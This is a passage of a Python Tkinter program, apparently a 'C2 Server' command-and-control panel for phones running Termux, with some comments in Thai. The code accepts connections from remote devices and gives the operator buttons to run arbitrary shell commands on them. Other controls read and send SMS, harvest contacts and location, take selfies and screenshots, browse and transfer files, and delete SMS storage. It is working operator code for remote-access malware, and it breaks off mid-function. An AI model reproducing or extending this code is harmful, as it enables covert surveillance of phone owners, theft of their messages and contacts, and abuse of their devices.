#!/usr/bin/env python3
"""
C2 SERVER GUI - Professional Command & Control Center
Full Termux Control | Install Packages | SMS | Battery Monitor | Notifications
รองรับหลายเครื่อง | Real-time Status | Original Tkinter Style
"""

import socket
import threading
import time
import base64
import os
import json
import tkinter as tk
from tkinter import ttk, scrolledtext, messagebox, filedialog
from datetime import datetime
import queue

# ================== CONFIGURATION ==================
HOST = '0.0.0.0'
PORT = 4444
BUFFER_SIZE = 65536
HEARTBEAT_TIMEOUT = 60

# ================== COLOR THEME (Original Engineer Style) ==================
COLORS = {
    'bg': '#1e1e1e',
    'bg_light': '#2d2d2d',
    'accent': '#007acc',
    'accent_dark': '#005a9e',
    'online': '#6a9955',
    'offline': '#f14c4c',
    'text': '#d4d4d4',
    'text_secondary': '#858585',
    'cyan': '#9cdcfe',
    'yellow': '#dcdcaa',
    'orange': '#ce9178',
    'terminal_bg': '#0a0a0a'
}

# ================== C2 SERVER GUI CLASS ==================

class C2ServerGUI:
    def __init__(self):
        self.root = tk.Tk()
        self.root.title("C2 SERVER - Command & Control Center v2.0")
        self.root.geometry("1400x850")
        self.root.configure(bg=COLORS['bg'])
        
        # Server variables
        self.server_socket = None
        self.server_running = False
        self.clients = {}
        self.client_counter = 0
        self.current_client_id = None
        self.message_queue = queue.Queue()
        self.response_queues = {}
        
        # Setup GUI
        self.setup_menu()
        self.setup_gui()
        
        # Start server
        self.start_server()
        
        # Start queue processor
        self.update_thread = threading.Thread(target=self.process_queue, daemon=True)
        self.update_thread.start()
        
        
        self.root.protocol("WM_DELETE_WINDOW", self.on_closing)
    
    def setup_menu(self):
        """สร้าง Menu Bar"""
        menubar = tk.Menu(self.root, bg=COLORS['bg'], fg=COLORS['text'])
        
        # File menu
        file_menu = tk.Menu(menubar, tearoff=0, bg=COLORS['bg_light'], fg=COLORS['text'])
        file_menu.add_command(label="Save Logs", command=self.save_logs)
        file_menu.add_separator()
        file_menu.add_command(label="Exit", command=self.on_closing)
        menubar.add_cascade(label="File", menu=file_menu)
        
        # Tools menu
        tools_menu = tk.Menu(menubar, tearoff=0, bg=COLORS['bg_light'], fg=COLORS['text'])
        tools_menu.add_command(label="Clear Console", command=self.clear_console)
        tools_menu.add_command(label="Open Logs Folder", command=self.open_logs_folder)
        menubar.add_cascade(label="Tools", menu=tools_menu)
        
        # Help menu
        help_menu = tk.Menu(menubar, tearoff=0, bg=COLORS['bg_light'], fg=COLORS['text'])
        help_menu.add_command(label="Commands Reference", command=self.show_commands)
        help_menu.add_command(label="About", command=self.show_about)
        menubar.add_cascade(label="Help", menu=help_menu)
        
        self.root.config(menu=menubar)
    
    def setup_gui(self):
        """สร้าง GUI ทั้งหมด"""
        # PanedWindow for resizable panels
        main_paned = tk.PanedWindow(self.root, bg=COLORS['bg'], sashwidth=5, sashrelief=tk.RAISED)
        main_paned.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        # ===== LEFT PANEL - CLIENTS =====
        left_frame = tk.Frame(main_paned, bg=COLORS['bg_light'], width=320)
        main_paned.add(left_frame, width=320)
        
        # Client header
        client_header = tk.Frame(left_frame, bg=COLORS['accent_dark'], height=40)
        client_header.pack(fill=tk.X)
        client_header.pack_propagate(False)
        
        tk.Label(client_header, text="CONNECTED DEVICES", 
                font=("Consolas", 11, "bold"), 
                bg=COLORS['accent_dark'], fg=COLORS['text']).pack(pady=10)
        
        # Client list with scrollbar
        client_list_frame = tk.Frame(left_frame, bg=COLORS['bg_light'])
        client_list_frame.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        self.client_listbox = tk.Listbox(client_list_frame, 
                                         bg=COLORS['bg'],
                                         fg=COLORS['text'],
                                         selectbackground=COLORS['accent'],
                                         selectforeground='white',
                                         font=("Consolas", 10),
                                         relief=tk.FLAT,
                                         highlightthickness=0,
                                         height=20)
        self.client_listbox.pack(side=tk.LEFT, fill=tk.BOTH, expand=True)
        
        scrollbar = tk.Scrollbar(client_list_frame, orient=tk.VERTICAL, 
                                 command=self.client_listbox.yview)
        scrollbar.pack(side=tk.RIGHT, fill=tk.Y)
        self.client_listbox.config(yscrollcommand=scrollbar.set)
        self.client_listbox.bind('<<ListboxSelect>>', self.on_client_select)
        
        # Stats frame
        stats_frame = tk.Frame(left_frame, bg=COLORS['bg_light'], height=80)
        stats_frame.pack(fill=tk.X, side=tk.BOTTOM)
        stats_frame.pack_propagate(False)
        
        self.server_status_label = tk.Label(stats_frame, text="● SERVER ACTIVE", 
                                            font=("Consolas", 10, "bold"),
                                            bg=COLORS['bg_light'],
                                            fg=COLORS['online'])
        self.server_status_label.pack(pady=5)
        
        self.client_count_label = tk.Label(stats_frame, text="Clients: 0",
                                           font=("Consolas", 9),
                                           bg=COLORS['bg_light'],
                                           fg=COLORS['text_secondary'])
        self.client_count_label.pack()
        
        # ===== RIGHT PANEL =====
        right_frame = tk.Frame(main_paned, bg=COLORS['bg'])
        main_paned.add(right_frame, width=1080)
        
        # Device info bar
        self.info_bar = tk.Frame(right_frame, bg=COLORS['accent_dark'], height=70)
        self.info_bar.pack(fill=tk.X)
        self.info_bar.pack_propagate(False)
        
        self.client_info_label = tk.Label(self.info_bar, text="No Device Selected",
                                          font=("Consolas", 12, "bold"),
                                          bg=COLORS['accent_dark'],
                                          fg=COLORS['text'])
        self.client_info_label.pack(side=tk.LEFT, padx=15, pady=10)
        
        self.client_battery_label = tk.Label(self.info_bar, text="",
                                             font=("Consolas", 10),
                                             bg=COLORS['accent_dark'],
                                             fg=COLORS['yellow'])
        self.client_battery_label.pack(side=tk.LEFT, padx=15)
        
        self.client_status_label = tk.Label(self.info_bar, text="⚫ OFFLINE",
                                            font=("Consolas", 10, "bold"),
                                            bg=COLORS['accent_dark'],
                                            fg=COLORS['offline'])
        self.client_status_label.pack(side=tk.RIGHT, padx=15)
        
        # Notebook Tabs
        self.notebook = ttk.Notebook(right_frame)
        self.notebook.pack(fill=tk.BOTH, expand=True, pady=5)
        
        # Tab 1: Terminal (Command)
        self.terminal_frame = tk.Frame(self.notebook, bg=COLORS['bg'])
        self.notebook.add(self.terminal_frame, text=">_ TERMINAL")
        self.setup_terminal_tab()
        
        # Tab 2: Package Manager
        self.pkg_frame = tk.Frame(self.notebook, bg=COLORS['bg'])
        self.notebook.add(self.pkg_frame, text="📦 PKG MANAGER")
        self.setup_pkg_tab()
        
        # Tab 3: SMS Control
        self.sms_frame = tk.Frame(self.notebook, bg=COLORS['bg'])
        self.notebook.add(self.sms_frame, text="💬 SMS CONTROL")
        self.setup_sms_tab()
        
        # Tab 4: Device Control
        self.device_frame = tk.Frame(self.notebook, bg=COLORS['bg'])
        self.notebook.add(self.device_frame, text="📱 DEVICE CTRL")
        self.setup_device_tab()
        
        # Tab 5: File Manager
        self.files_frame = tk.Frame(self.notebook, bg=COLORS['bg'])
        self.notebook.add(self.files_frame, text="📁 FILE MANAGER")
        self.setup_files_tab()
        
        # Tab 6: Camera
        self.camera_frame = tk.Frame(self.notebook, bg=COLORS['bg'])
        self.notebook.add(self.camera_frame, text="📸 CAMERA")
        self.setup_camera_tab()
        
        # Status bar
        self.status_bar = tk.Label(right_frame, text="Ready", 
                                   bg=COLORS['bg_light'], 
                                   fg=COLORS['text_secondary'],
                                   anchor=tk.W,
                                   font=("Consolas", 9))
        self.status_bar.pack(fill=tk.X, side=tk.BOTTOM)
    
    def setup_terminal_tab(self):
        """Terminal/Command Tab"""
        # Output area
        self.terminal_output = scrolledtext.ScrolledText(self.terminal_frame,
                                                          bg=COLORS['terminal_bg'],
                                                          fg=COLORS['cyan'],
                                                          font=("Consolas", 10),
                                                          relief=tk.FLAT,
                                                          wrap=tk.WORD)
        self.terminal_output.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        self.terminal_output.config(state=tk.DISABLED)
        
        # Quick command buttons
        quick_frame = tk.Frame(self.terminal_frame, bg=COLORS['bg_light'])
        quick_frame.pack(fill=tk.X, padx=5, pady=(0, 5))
        
        quick_cmds = [
            ("INFO", "info"), ("BATTERY", "termux-battery-status"),
            ("CAMERA", "camselfie"), ("SCREENSHOT", "screenshot"),
            ("LOCATION", "location"), ("CONTACTS", "contacts"),
            ("SMS INBOX", "termux-sms-list"), ("DEVICE INFO", "getprop ro.product.model")
        ]
        
        row = 0
        for i, (text, cmd) in enumerate(quick_cmds):
            btn = tk.Button(quick_frame, text=text, command=lambda c=cmd: self.send_terminal_cmd(c),
                           bg=COLORS['bg'], fg=COLORS['text'],
                           relief=tk.FLAT, cursor="hand2",
                           font=("Consolas", 9))
            btn.grid(row=row, column=i % 4, padx=2, pady=2, sticky="ew")
            if (i + 1) % 4 == 0:
                row += 1
        
        # Command input
        input_frame = tk.Frame(self.terminal_frame, bg=COLORS['bg_light'])
        input_frame.pack(fill=tk.X, padx=5, pady=(0, 5))
        
        tk.Label(input_frame, text="$>", bg=COLORS['bg_light'], 
                fg=COLORS['cyan'], font=("Consolas", 11, "bold")).pack(side=tk.LEFT, padx=5)
        
        self.terminal_entry = tk.Entry(input_frame, bg=COLORS['terminal_bg'],
                                       fg=COLORS['text'],
                                       font=("Consolas", 11),
                                       relief=tk.FLAT,
                                       insertbackground=COLORS['accent'])
        self.terminal_entry.pack(side=tk.LEFT, fill=tk.X, expand=True, padx=5)
        
        send_btn = tk.Button(input_frame, text="EXEC", command=self.send_terminal_cmd,
                            bg=COLORS['accent'], fg='white',
                            font=("Consolas", 9, "bold"),
                            relief=tk.FLAT, cursor="hand2")
        send_btn.pack(side=tk.RIGHT, padx=5)
        
        self.terminal_entry.bind('<Return>', lambda e: self.send_terminal_cmd())
    
    def setup_pkg_tab(self):
        """Package Manager Tab"""
        # Package list
        pkg_frame_left = tk.Frame(self.pkg_frame, bg=COLORS['bg'])
        pkg_frame_left.pack(side=tk.LEFT, fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        tk.Label(pkg_frame_left, text="Installed Packages", font=("Consolas", 10, "bold"),
                bg=COLORS['bg'], fg=COLORS['yellow']).pack(anchor=tk.W)
        
        self.pkg_listbox = tk.Listbox(pkg_frame_left, bg=COLORS['terminal_bg'],
                                      fg=COLORS['text'], font=("Consolas", 9),
                                      relief=tk.FLAT, height=15)
        self.pkg_listbox.pack(fill=tk.BOTH, expand=True, pady=5)
        
        # Package actions
        pkg_frame_right = tk.Frame(self.pkg_frame, bg=COLORS['bg_light'], width=300)
        pkg_frame_right.pack(side=tk.RIGHT, fill=tk.Y, padx=5, pady=5)
        pkg_frame_right.pack_propagate(False)
        
        tk.Label(pkg_frame_right, text="Package Manager", font=("Consolas", 11, "bold"),
                bg=COLORS['bg_light'], fg=COLORS['accent']).pack(pady=10)
        
        tk.Label(pkg_frame_right, text="Package Name:", bg=COLORS['bg_light'],
                fg=COLORS['text']).pack(anchor=tk.W, padx=10)
        
        self.pkg_entry = tk.Entry(pkg_frame_right, bg=COLORS['bg'],
                                  fg=COLORS['text'], font=("Consolas", 10),
                                  relief=tk.FLAT)
        self.pkg_entry.pack(fill=tk.X, padx=10, pady=5)
        
        tk.Button(pkg_frame_right, text="📦 INSTALL", command=lambda: self.run_pkg_cmd("install"),
                 bg=COLORS['online'], fg='black', font=("Consolas", 10, "bold"),
                 relief=tk.FLAT, cursor="hand2").pack(fill=tk.X, padx=10, pady=5)
        
        tk.Button(pkg_frame_right, text="🗑️ REMOVE", command=lambda: self.run_pkg_cmd("uninstall"),
                 bg=COLORS['offline'], fg='white', font=("Consolas", 10, "bold"),
                 relief=tk.FLAT, cursor="hand2").pack(fill=tk.X, padx=10, pady=5)
        
        tk.Button(pkg_frame_right, text="🔄 UPDATE", command=lambda: self.run_pkg_cmd("update"),
                 bg=COLORS['accent'], fg='white', font=("Consolas", 10, "bold"),
                 relief=tk.FLAT, cursor="hand2").pack(fill=tk.X, padx=10, pady=5)
        
        tk.Button(pkg_frame_right, text="📋 LIST ALL", command=lambda: self.run_pkg_cmd("list-all"),
                 bg=COLORS['bg'], fg=COLORS['text'], font=("Consolas", 10),
                 relief=tk.FLAT, cursor="hand2").pack(fill=tk.X, padx=10, pady=5)
        
        tk.Button(pkg_frame_right, text="🔍 LIST INSTALLED", command=lambda: self.run_pkg_cmd("list-installed"),
                 bg=COLORS['bg'], fg=COLORS['text'], font=("Consolas", 10),
                 relief=tk.FLAT, cursor="hand2").pack(fill=tk.X, padx=10, pady=5)
        
        # Output area
        self.pkg_output = scrolledtext.ScrolledText(self.pkg_frame,
                                                     bg=COLORS['terminal_bg'],
                                                     fg=COLORS['text'],
                                                     font=("Consolas", 9),
                                                     height=8,
                                                     relief=tk.FLAT)
        self.pkg_output.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
    
    def setup_sms_tab(self):
        """SMS Control Tab"""
        # SMS sending frame
        send_frame = tk.LabelFrame(self.sms_frame, text="Send SMS", 
                                   bg=COLORS['bg_light'], fg=COLORS['accent'],
                                   font=("Consolas", 10, "bold"))
        send_frame.pack(fill=tk.X, padx=10, pady=5)
        
        tk.Label(send_frame, text="Phone Number:", bg=COLORS['bg_light'],
                fg=COLORS['text']).grid(row=0, column=0, padx=10, pady=5, sticky=tk.W)
        
        self.sms_number = tk.Entry(send_frame, bg=COLORS['bg'],
                                   fg=COLORS['text'], font=("Consolas", 11),
                                   relief=tk.FLAT, width=20)
        self.sms_number.grid(row=0, column=1, padx=10, pady=5)
        
        tk.Label(send_frame, text="Message:", bg=COLORS['bg_light'],
                fg=COLORS['text']).grid(row=1, column=0, padx=10, pady=5, sticky=tk.NW)
        
        self.sms_message = tk.Text(send_frame, bg=COLORS['bg'],
                                   fg=COLORS['text'], font=("Consolas", 10),
                                   relief=tk.FLAT, height=4, width=40)
        self.sms_message.grid(row=1, column=1, padx=10, pady=5)
        
        tk.Button(send_frame, text="📤 SEND SMS", command=self.send_sms,
                 bg=COLORS['accent'], fg='white', font=("Consolas", 10, "bold"),
                 relief=tk.FLAT, cursor="hand2").grid(row=2, column=1, padx=10, pady=10, sticky=tk.E)
        
        # SMS inbox
        inbox_frame = tk.LabelFrame(self.sms_frame, text="SMS Inbox", 
                                    bg=COLORS['bg_light'], fg=COLORS['accent'],
                                    font=("Consolas", 10, "bold"))
        inbox_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=5)
        
        self.sms_inbox = scrolledtext.ScrolledText(inbox_frame,
                                                    bg=COLORS['terminal_bg'],
                                                    fg=COLORS['text'],
                                                    font=("Consolas", 9),
                                                    relief=tk.FLAT,
                                                    height=12)
        self.sms_inbox.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        btn_frame = tk.Frame(inbox_frame, bg=COLORS['bg_light'])
        btn_frame.pack(fill=tk.X, pady=5)
        
        tk.Button(btn_frame, text="🔄 REFRESH INBOX", command=self.refresh_sms_inbox,
                 bg=COLORS['bg'], fg=COLORS['text'], relief=tk.FLAT,
                 cursor="hand2").pack(side=tk.LEFT, padx=5)
        
        tk.Button(btn_frame, text="🗑️ CLEAR SMS", command=self.clear_sms,
                 bg=COLORS['offline'], fg='white', relief=tk.FLAT,
                 cursor="hand2").pack(side=tk.LEFT, padx=5)
    
    def setup_device_tab(self):
        """Device Control Tab"""
        # Device info
        info_frame = tk.LabelFrame(self.device_frame, text="Device Information",
                                   bg=COLORS['bg_light'], fg=COLORS['accent'])
        info_frame.pack(fill=tk.X, padx=10, pady=5)
        
        self.device_info_text = scrolledtext.ScrolledText(info_frame,
                                                           bg=COLORS['terminal_bg'],
                                                           fg=COLORS['text'],
                                                           font=("Consolas", 10),
                                                           height=8,
                                                           relief=tk.FLAT)
        self.device_info_text.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        # Control buttons
        ctrl_frame = tk.LabelFrame(self.device_frame, text="Device Control",
                                   bg=COLORS['bg_light'], fg=COLORS['accent'])
        ctrl_frame.pack(fill=tk.X, padx=10, pady=5)
        
        buttons = [
            ("🔋 Get Battery", "termux-battery-status"),
            ("📍 Get Location", "location"),
            ("📞 Get Contacts", "contacts"),
            ("📸 Take Selfie", "camselfie"),
            ("📺 Screenshot", "screenshot"),
            ("📜 Get SMS Inbox", "termux-sms-list"),
            ("🔔 Send Notification", None),
            ("📳 Vibrate Device", "vibrate 500"),
            ("💬 Show Toast", None),
            ("🔊 Volume Up", "termux-volume music 100"),
            ("🔉 Volume Down", "termux-volume music 30"),
            ("📱 Device Info", "getprop ro.product.model")
        ]
        
        row, col = 0, 0
        for text, cmd in buttons:
            if cmd is None:
                if text == "🔔 Send Notification":
                    btn = tk.Button(ctrl_frame, text=text, command=self.show_notification_dialog,
                                   bg=COLORS['accent'], fg='white', relief=tk.FLAT, cursor="hand2")
                elif text == "💬 Show Toast":
                    btn = tk.Button(ctrl_frame, text=text, command=self.show_toast_dialog,
                                   bg=COLORS['yellow'], fg='black', relief=tk.FLAT, cursor="hand2")
                else:
                    continue
            else:
                btn = tk.Button(ctrl_frame, text=text, command=lambda c=cmd: self.send_terminal_cmd(c),
                               bg=COLORS['bg'], fg=COLORS['text'], relief=tk.FLAT, cursor="hand2")
            
            btn.grid(row=row, column=col, padx=5, pady=5, sticky="ew")
            col += 1
            if col > 3:
                col = 0
                row += 1
        
        for i in range(4):
            ctrl_frame.columnconfigure(i, weight=1)
    
    def setup_files_tab(self):
        """File Manager Tab"""
        # Current path
        path_frame = tk.Frame(self.files_frame, bg=COLORS['bg_light'])
        path_frame.pack(fill=tk.X, padx=5, pady=5)
        
        tk.Label(path_frame, text="Path:", bg=COLORS['bg_light'],
                fg=COLORS['text']).pack(side=tk.LEFT, padx=5)
        
        self.current_path_label = tk.Label(path_frame, text="/",
                                           bg=COLORS['bg_light'],
                                           fg=COLORS['cyan'],
                                           font=("Consolas", 10))
        self.current_path_label.pack(side=tk.LEFT, padx=5)
        
        tk.Button(path_frame, text="🔄", command=self.refresh_files,
                 bg=COLORS['bg'], fg=COLORS['text'], relief=tk.FLAT,
                 cursor="hand2").pack(side=tk.RIGHT, padx=5)
        
        # File list
        self.file_listbox = tk.Listbox(self.files_frame, bg=COLORS['terminal_bg'],
                                       fg=COLORS['text'], font=("Consolas", 10),
                                       relief=tk.FLAT, selectbackground=COLORS['accent'])
        self.file_listbox.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        # File actions
        action_frame = tk.Frame(self.files_frame, bg=COLORS['bg_light'])
        action_frame.pack(fill=tk.X, padx=5, pady=5)
        
        tk.Button(action_frame, text="📥 Download", command=self.download_selected_file,
                 bg=COLORS['accent'], fg='white', relief=tk.FLAT,
                 cursor="hand2").pack(side=tk.LEFT, padx=5)
        
        tk.Button(action_frame, text="📤 Upload", command=self.upload_file,
                 bg=COLORS['cyan'], fg='black', relief=tk.FLAT,
                 cursor="hand2").pack(side=tk.LEFT, padx=5)
        
        tk.Button(action_frame, text="📁 CD", command=self.cd_selected,
                 bg=COLORS['bg'], fg=COLORS['text'], relief=tk.FLAT,
                 cursor="hand2").pack(side=tk.LEFT, padx=5)
        
        self.file_listbox.bind('<Double-Button-1>', lambda e: self.cd_selected())
    
    def setup_camera_tab(self):
        """Camera Tab"""
        # Camera preview placeholder
        preview_frame = tk.Frame(self.camera_frame, bg=COLORS['bg_light'],
                                 height=300, width=400)
        preview_frame.pack(pady=10)
        preview_frame.pack_propagate(False)
        
        self.camera_preview = tk.Label(preview_frame, text="📸\nCamera Preview\n\nClick 'Take Selfie'",
                                       bg=COLORS['bg'], fg=COLORS['text_secondary'],
                                       font=("Consolas", 14), justify=tk.CENTER)
        self.camera_preview.pack(fill=tk.BOTH, expand=True)
        
        # Control buttons
        btn_frame = tk.Frame(self.camera_frame, bg=COLORS['bg'])
        btn_frame.pack()
        
        tk.Button(btn_frame, text="📸 TAKE SELFIE", command=lambda: self.send_terminal_cmd("camselfie"),
                 bg=COLORS['accent'], fg='white', font=("Consolas", 12, "bold"),
                 relief=tk.FLAT, cursor="hand2", padx=20, pady=10).pack(pady=10)
        
        # Camera output
        self.camera_output = scrolledtext.ScrolledText(self.camera_frame,
                                                        bg=COLORS['terminal_bg'],
                                                        fg=COLORS['text'],
                                                        font=("Consolas", 9),
                                                        height=8,
                                                        relief=tk.FLAT)
        self.camera_output.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
    
    # ================== SERVER FUNCTIONS ==================
    
    def start_server(self):
        """Start C2 Server"""
        try:
            self.server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.server_socket.bind((HOST, PORT))
            self.server_socket.listen(50)
            self.server_running = True
            
            self.log_message(f"Server started on {HOST}:{PORT}", "success")
            self.status_bar.config(text=f"Server running on {HOST}:{PORT}")
            
            accept_thread = threading.Thread(target=self.accept_clients, daemon=True)
            accept_thread.start()
            
        except Exception as e:
            self.log_message(f"Failed to start server: {e}", "error")
            messagebox.showerror("Error", f"Cannot start server: {e}")
    
    def accept_clients(self):
        """Accept client connections"""
        while self.server_running:
            try:
                client_socket, addr = self.server_socket.accept()
                self.client_counter += 1
                client_id = self.client_counter
                
                # Handshake
                try:
                    client_socket.send("HELLO".encode('utf-8'))
                    response = client_socket.recv(1024).decode('utf-8').strip()
                    
                    if response != "IM_CLIENT":
                        client_socket.close()
                        continue
                    
                    client_socket.send("AUTH_OK".encode('utf-8'))
                    
                    # Receive device info
                    device_info_json = client_socket.recv(BUFFER_SIZE).decode('utf-8', errors='ignore')
                    device_info = json.loads(device_info_json) if device_info_json else {}
                    
                    # Store client
                    with threading.Lock():
                        self.clients[client_id] = {
                            "socket": client_socket,
                            "addr": addr,
                            "info": device_info,
                            "status": "online",
                            "last_seen": time.time(),
                            "response_queue": queue.Queue()
                        }
                        self.response_queues[client_id] = self.clients[client_id]["response_queue"]
                    
                    # Update UI
                    self.message_queue.put(("add_client", client_id, device_info))
                    self.log_message(f"Client #{client_id} connected: {addr[0]} - {device_info.get('device_model', 'Unknown')}", "success")
                    
                    # Start client handler
                    handler_thread = threading.Thread(target=self.handle_client, args=(client_id, client_socket))
                    handler_thread.daemon = True
                    handler_thread.start()
                    
                except Exception as e:
                    client_socket.close()
                    
            except Exception as e:
                if self.server_running:
                    pass
    
    def handle_client(self, client_id, client_socket):
        """Handle individual client"""
        while self.server_running and client_id in self.clients:
            try:
                client_socket.settimeout(30)
                data = client_socket.recv(BUFFER_SIZE).decode('utf-8', errors='ignore').strip()
                client_socket.settimeout(None)
                
                if not data:
                    continue
                
                if data.startswith("HB:"):
                    with threading.Lock():
                        if client_id in self.clients:
                            self.clients[client_id]["last_seen"] = time.time()
                    
                    # Update battery info if available
                    try:
                        hb_data = json.loads(data[3:])
                        if "battery" in hb_data:
                            self.message_queue.put(("battery_update", client_id, hb_data["battery"]))
                    except:
                        pass
                
                elif data.startswith("CAM_IMAGE:") or data.startswith("SCREENSHOT:"):
                    self.message_queue.put(("image", client_id, data))
                
                elif data.startswith("FILE_DATA:"):
                    self.message_queue.put(("file_data", client_id, data))
                
                else:
                    self.message_queue.put(("response", client_id, data))
                    
            except socket.timeout:
                continue
            except ConnectionResetError:
                break
            except Exception:
                break
        
        # Cleanup
        with threading.Lock():
            if client_id in self.clients:
                del self.clients[client_id]
                del self.response_queues[client_id]
        self.message_queue.put(("remove_client", client_id, None))
        self.log_message(f"Client #{client_id} disconnected", "warning")
    
    def send_command(self, client_id, command, wait_response=True, timeout=30):
        """Send command to client and optionally wait for response"""
        if client_id not in self.clients:
            return "Error: Client not found"
        
        try:
            client_socket = self.clients[client_id]["socket"]
            client_socket.send(command.encode('utf-8'))
            
            if wait_response:
                # Wait for response in queue
                queue_obj = self.response_queues.get(client_id)
                if queue_obj:
                    try:
                        return queue_obj.get(timeout=timeout)
                    except queue.Empty:
                        return "Timeout: No response from client"
            return "Command sent"
        except Exception as e:
            return f"Error: {e}"
    
    # ================== COMMAND HANDLERS ==================
    
    def send_terminal_cmd(self, cmd=None):
        """Send terminal command to selected client"""
        if not self.current_client_id:
            self.log_message("No client selected", "warning")
            return
        
        if cmd is None:
            cmd = self.terminal_entry.get().strip()
            if not cmd:
                return
            self.terminal_entry.delete(0, tk.END)
        
        self.append_terminal(f"$> {cmd}", "input")
        
        response = self.send_command(self.current_client_id, cmd, wait_response=True, timeout=30)
        self.append_terminal(response, "output")
    
    def append_terminal(self, text, type_="output"):
        """Append to terminal output"""
        self.terminal_output.config(state=tk.NORMAL)
        timestamp = datetime.now().strftime("%H:%M:%S")
        
        if type_ == "input":
            self.terminal_output.insert(tk.END, f"\n[{timestamp}] ", "time")
            self.terminal_output.insert(tk.END, f"{text}\n", "input")
        else:
            self.terminal_output.insert(tk.END, f"[{timestamp}] {text}\n", "output")
        
        self.terminal_output.see(tk.END)
        self.terminal_output.config(state=tk.DISABLED)
        
        # Configure tags
        self.terminal_output.tag_config("time", foreground=COLORS['text_secondary'])
        self.terminal_output.tag_config("input", foreground=COLORS['yellow'])
        self.terminal_output.tag_config("output", foreground=COLORS['cyan'])
    
    def run_pkg_cmd(self, action):
        """Run package manager command"""
        if not self.current_client_id:
            self.log_message("No client selected", "warning")
            return
        
        package = self.pkg_entry.get().strip()
        
        if action == "install":
            if not package:
                self.log_message("Enter package name", "warning")
                return
            cmd = f"pkg install {package} -y"
        elif action == "uninstall":
            if not package:
                self.log_message("Enter package name", "warning")
                return
            cmd = f"pkg uninstall {package} -y"
        elif action == "update":
            cmd = "pkg update -y"
        elif action == "list-all":
            cmd = "pkg list-all | head -50"
        elif action == "list-installed":
            cmd = "pkg list-installed"
        else:
            return
        
        self.append_terminal(f"$> {cmd}", "input")
        self.pkg_output.insert(tk.END, f"\n[{datetime.now().strftime('%H:%M:%S')}] Running: {cmd}\n")
        
        response = self.send_command(self.current_client_id, cmd, wait_response=True, timeout=60)
        self.pkg_output.insert(tk.END, f"{response}\n")
        self.pkg_output.see(tk.END)
        
        self.log_message(f"PKG {action}: {cmd}", "info")
    
    def send_sms(self):
        """Send SMS via target device"""
        if not self.current_client_id:
            self.log_message("No client selected", "warning")
            return
        
        number = self.sms_number.get().strip()
        message = self.sms_message.get("1.0", tk.END).strip()
        
        if not number or not message:
            self.log_message("Enter phone number and message", "warning")
            return
        
        cmd = f'sms "{number}" "{message}"'
        response = self.send_command(self.current_client_id, cmd, wait_response=True, timeout=30)
        
        self.log_message(f"SMS sent to {number}: {response[:100]}", "info")
        
        # Clear message
        self.sms_message.delete("1.0", tk.END)
    
    def refresh_sms_inbox(self):
        """Refresh SMS inbox"""
        if not self.current_client_id:
            self.log_message("No client selected", "warning")
            return
        
        response = self.send_command(self.current_client_id, "termux-sms-list", wait_response=True, timeout=30)
        
        self.sms_inbox.delete("1.0", tk.END)
        self.sms_inbox.insert(tk.END, response)
        self.log_message("SMS inbox refreshed", "success")
    
    def clear_sms(self):
        """Clear SMS on device"""
        if not self.current_client_id:
            self.log_message("No client selected", "warning")
            return
        
        if messagebox.askyesno("Confirm", "Clear all SMS on the device?"):
            response = self.send_command(self.current_client_id, "rm -rf ~/storage/shared/sms/*", wait_response=True)
            self.log_message(f"Clear SMS result: {response}", "info")
    
    def show_notification_dialog(self):
        """Show notification dialog"""
        if not self.current_client_id:
            self.log_message("No client selected", "warning")
            return
        
        dialog = tk.Toplevel(self.root)
        dialog.title("Send Notification")
        dialog.geometry("400x300")
        dialog.configure(bg=COLORS['bg'])
        
        tk.Label(dialog, text="Title:", bg=COLORS['bg'], fg=COLORS['text']).pack(pady=5)
        title_entry = tk.Entry(dialog, bg=COLORS['bg_light'], fg=COLORS['text'], width=50)
        title_entry.pack(pady=5)
        
        tk.Label(dialog, text="Message:", bg=COLORS['bg'], fg=COLORS['text']).pack(pady=5)
        msg_text = tk.Text(dialog, bg=COLORS['bg_light'], fg=COLORS['text'], height=5, width=50)
        msg_text.pack(pady=5)
        
        def send_notif():
            title = title_entry.get().strip()
            message = msg_text.get("1.0", tk.END).strip()
            if title and message:
                cmd = f'notify "{title}" "{message}"'
                self.send_command(self.current_client_id, cmd, wait_response=False)
                self.log_message(f"Notification sent: {title}", "info")
                dialog.destroy()
        
        tk.Button(dialog, text="SEND", command=send_notif,
                 bg=COLORS['accent'], fg='white', relief=tk.FLAT).pack(pady=10)
    
    def show_toast_dialog(self):
        """Show toast dialog"""
        if not self.current_client_id:
            self.log_message("No client selected", "warning")
            return
        
        dialog = tk.Toplevel(self.root)
        dialog.title("Show Toast")
        dialog.geometry("400x150")
        dialog.configure(bg=COLORS['bg'])
        
        tk.Label(dialog, text="Toast Message:", bg=COLORS['bg'], fg=COLORS['text']).pack(pady=5)
        toast_entry = tk.Entry(dialog, bg=COLORS['bg_light'], fg=COLORS['text'], width=50)
        toast_entry.pack(pady=5)
        
        def send_toast():
            message = toast_entry.get().strip()
            if message:
                cmd = f'toast "{message}"'
                self.send_command(self.current_client_id, cmd, wait_response=False)
                self.log_message(f"Toast sent: {message}", "info")
                dialog.destroy()
        
        tk.Button(dialog, text="SHOW", command=send_toast,
                 bg=COLORS['accent'], fg='white', relief=tk.FLAT).pack(pady=10)
    
    def refresh_files(self):
        """Refresh file list"""
        if not self.current_client_id:
            self.log_message("No client selected", "warning")
            return
        
        # Get current path first
        pwd_response = self.send_command(self.current_client_id, "pwd", wait_response=True, timeout=10)
        self.current_path_label.config(text=pwd_response.strip())
        
        # Get file list
        response = self.send_command(self.current_client_id, "ls -la", wait_response=True, timeout=15)
        
        self.file_listbox.delete(0, tk.END)
        for line in response.split('\n'):
            if line.strip():
                self.file_listbox.insert(tk.END, line)
    
    def download_selected_file(self):
        """Download selected file"""
        if not self.current_client_id:
            self.log_message("No client selected", "warning")
            return
        
        selection = self.file_listbox.curselection()
        if not selection:
            return
        
        line = self.file_listbox.get(selection[0])
        # Extract filename from ls output
        parts = line.split()
        if parts:
            filename = parts[-1]
